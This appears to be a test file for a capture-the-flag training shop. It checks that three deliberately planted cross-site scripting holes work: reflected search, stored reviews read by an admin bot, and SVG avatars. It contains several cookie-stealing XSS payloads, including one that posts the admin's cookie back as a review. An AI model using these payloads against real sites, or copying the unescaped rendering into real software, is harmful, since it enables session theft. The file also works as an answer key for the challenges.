// Challenges 7-9 (owner C): Cross-Site Scripting.
// Each test shows the attack works and that normal use still works.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { startShop } = require('../helpers/server');
const { Client } = require('../helpers/client');
const { startBot } = require('../../bot/admin-bot');
const flag = require('../../config/flags');

let shop;
before(async () => { shop = await startShop(); });
after(() => shop.close());

// Challenge 7 - Echo Echo (reflected XSS in the product search heading). Support opens the searches
// that players report; the flag is in the cookie of the support employee, never in the player's.
const XSS = '<script>alert(document.cookie)</script>';
const search = async (q) => (await new Client(shop.url).get(`/products?q=${encodeURIComponent(q)}`)).text;
async function report(q) {
  const c = new Client(shop.url);
  const res = await c.post('/products/report', { q });
  assert.equal(res.status, 302);
  return (await c.get('/cart')).text; // the next page shows what support saw
}

test('7: the search term is reflected without HTML escaping', async () => {
  assert.ok((await search(XSS)).includes(XSS), 'the payload should be reflected verbatim, not escaped');
});

for (const payload of [XSS, '<img src=x onerror=alert(document.cookie)>', '<svg onload=alert(document.cookie)>', '"><script>prompt(document.cookie)</script>']) {
  test(`7: a reported search that runs ${payload} gives flag 7`, async () => {
    assert.ok((await report(payload)).includes(flag(7)));
  });
}

test('7: without a script that runs, no response contains flag 7', async () => {
  const res = await fetch(`${shop.url}/products?q=${encodeURIComponent(XSS)}`);
  assert.doesNotMatch(JSON.stringify([...res.headers]) + await res.text(), /CMCTF/);
  const normal = await report('mug');
  assert.match(normal, /nothing unusual/i);
  assert.doesNotMatch(normal, /CMCTF\{/);
  assert.doesNotMatch(await report('alert(document.cookie)'), /CMCTF\{/);
});

test('7: an endless script does not block the shop', async () => {
  const pending = report('<script>while (true) {}</script>');
  await new Promise((r) => setTimeout(r, 1000));
  const started = Date.now();
  assert.equal((await new Client(shop.url).get('/')).status, 200);
  assert.ok(Date.now() - started < 1000, 'the shop should answer while support is stuck');
  assert.match(await pending, /nothing unusual/i);
});

test('7: a normal search still lists matching products and leaks no flag', async () => {
  const html = await search('mug');
  assert.match(html, /Coffee Mug/);
  assert.doesNotMatch(html, /CMCTF\{/);
});

// Challenge 8 - Poisoned Review (stored XSS, the admin bot reads new reviews)
test('8: a stored review is rendered without HTML escaping', async () => {
  const c = new Client(shop.url);
  await c.login('alice', 'alice2026!');
  const payload = '<script>document.title="xss"</script>';
  await c.post('/products/2/reviews', { rating: '5', comment: payload });
  const page = (await c.get('/products/2')).text;
  assert.ok(page.includes(payload), 'the stored comment should be rendered verbatim, not escaped');
});

test('8: a stored review runs in the admin bot and steals its cookie (flag 8)', async () => {
  const bot = startBot({ baseUrl: shop.url, intervalMs: 10000000 });
  await new Promise((r) => setTimeout(r, 300)); // let the first pass (login + seeded reviews) finish

  // The attacker plants a review whose script sends the admin's cookie back as a new review.
  const attacker = new Client(shop.url);
  await attacker.login('bob', 'B0b-the-builder');
  const payload = "<script>fetch('/products/4/reviews',{method:'POST',"
    + "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
    + "body:'rating=5&comment='+encodeURIComponent(document.cookie)})</script>";
  await attacker.post('/products/4/reviews', { rating: '5', comment: payload });

  await bot.tick(); // the admin reads the new review; the script runs in its session
  await new Promise((r) => setTimeout(r, 500)); // let the exfiltration request complete
  bot.stop();

  const page = (await new Client(shop.url).get('/products/4')).text;
  assert.ok(page.includes(flag(8)), 'the admin cookie (flag 8) should be stolen and posted back');
});

// Challenge 9 - Avatar Bomb (an uploaded SVG avatar runs script when opened directly). A moderator
// opens every new SVG avatar; the flag is in the moderator's cookie.
async function uploadAvatar(client, svg) {
  const fd = new FormData();
  fd.append('avatar', new Blob([svg], { type: 'image/svg+xml' }), 'avatar.svg');
  await fetch(`${shop.url}/profile/avatar`, {
    method: 'POST', redirect: 'manual', headers: { Cookie: client.cookieHeader() }, body: fd,
  });
  const profile = (await client.get('/profile')).text;
  return { profile, url: profile.match(/\/uploads\/[A-Za-z0-9._-]+/)[0] };
}
const SVG = (content, attributes = '') => `<svg xmlns="http://www.w3.org/2000/svg"${attributes}>${content}</svg>`;

test('9: an uploaded SVG avatar is served inline as image/svg+xml with its script intact', async () => {
  const c = new Client(shop.url);
  await c.login('alice', 'alice2026!');
  const { url } = await uploadAvatar(c, SVG(XSS));
  const res = await fetch(`${shop.url}${url}`);
  assert.match(res.headers.get('content-type'), /image\/svg\+xml/);
  assert.ok((await res.text()).includes(XSS), 'the SVG script should be served intact');
});

for (const [name, svg] of [['a script element', SVG(XSS)], ['an onload handler', SVG('', ' onload="alert(document.cookie)"')]]) {
  test(`9: an SVG avatar with ${name} runs for the moderator and gives flag 9`, async () => {
    const c = new Client(shop.url);
    await c.login('bob', 'B0b-the-builder');
    assert.ok((await uploadAvatar(c, svg)).profile.includes(flag(9)));
  });
}

test('9: without a script that runs, no response contains flag 9', async () => {
  const c = new Client(shop.url);
  await c.login('bob', 'B0b-the-builder');
  for (const svg of [SVG('<rect width="10" height="10"/>'), '<svg><script>broken']) {
    const { profile, url } = await uploadAvatar(c, svg);
    assert.match(profile, /nothing unusual/i);
    const res = await fetch(`${shop.url}${url}`);
    assert.doesNotMatch(profile + JSON.stringify([...res.headers]) + await res.text(), /CMCTF/);
  }
});
